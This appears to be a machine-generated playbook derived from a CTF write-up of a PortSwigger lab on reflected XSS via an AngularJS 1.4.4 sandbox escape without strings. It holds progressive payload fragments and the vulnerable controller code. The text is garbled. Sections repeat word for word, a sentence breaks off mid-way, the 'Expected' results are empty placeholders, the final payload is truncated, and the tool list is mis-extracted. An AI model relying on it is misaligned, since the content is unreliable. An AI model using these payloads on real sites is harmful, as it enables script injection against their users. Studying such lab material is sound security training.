# Reflected XSS with AngularJS sandbox escape without strings

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F22851943F1F6EFC`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/Cross-Site-Scripting/XSS-27/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Cross-Site-Scripting/XSS-27/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Reflected XSS with AngularJS sandbox escape without strings! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★★★☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Reflected XSS with AngularJS sandbox escape without strings! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★★★☆☆☆

## Objective

Reproduce the documented solution for Reflected XSS with AngularJS sandbox escape without strings and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Exploitation (command 2)
- Exploitation (command 3)

## Tools

strings

## Phases

### exploitation: Exploitation

Home page: In here, we can see there is a search box. Let's search something: As you can, our input is reflected to the web page. View source page: As you can see, the search functionality is using AngularJS 1.4.4. Also, our input is being rendered as a template: {{value}}. Let's try to use an AngularJS sandbox bypass in PayloadAllTheThings: However, it doesn't work. In the lab's background, it said: This lab uses AngularJS in an unusual way where the $eval function is not available and you will

```js
1&toString()
```

**Expected:** [...]

    angular.module('labApp', []).controller('vulnCtrl',function($scope, $parse) {
        $scope.query = {};
        var key = 'search';
        $scope.query[key] = 'test';
        $scope.value = $parse(key)($scope.query);
    });
    1 search results for {{value}}

### exploitation: Exploitation (command 2)

Home page: In here, we can see there is a search box. Let's search something: As you can, our input is reflected to the web page. View source page: As you can see, the search functionality is using AngularJS 1.4.4. Also, our input is being rendered as a template: {{value}}. Let's try to use an AngularJS sandbox bypass in PayloadAllTheThings: However, it doesn't work. In the lab's background, it said: This lab uses AngularJS in an unusual way where the $eval function is not available and you will

```js
1&toString().constructor.prototype.charAt=[].join;
```

**Expected:** [...]

    angular.module('labApp', []).controller('vulnCtrl',function($scope, $parse) {
        $scope.query = {};
        var key = 'search';
        $scope.query[key] = 'test';
        $scope.value = $parse(key)($scope.query);
    });
    1 search results for {{value}}

### exploitation: Exploitation (command 3)

Home page: In here, we can see there is a search box. Let's search something: As you can, our input is reflected to the web page. View source page: As you can see, the search functionality is using AngularJS 1.4.4. Also, our input is being rendered as a template: {{value}}. Let's try to use an AngularJS sandbox bypass in PayloadAllTheThings: However, it doesn't work. In the lab's background, it said: This lab uses AngularJS in an unusual way where the $eval function is not available and you will

```js
1&toString().constructor.prototype.charAt=[].join;[1]|orderBy:
```

**Expected:** [...]

    angular.module('labApp', []).controller('vulnCtrl',function($scope, $parse) {
        $scope.query = {};
        var key = 'search';
        $scope.query[key] = 'test';
        $scope.value = $parse(key)($scope.query);
    });
    1 search results for {{value}}

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/Cross-Site-Scripting/XSS-27/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Cross-Site-Scripting/XSS-27/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
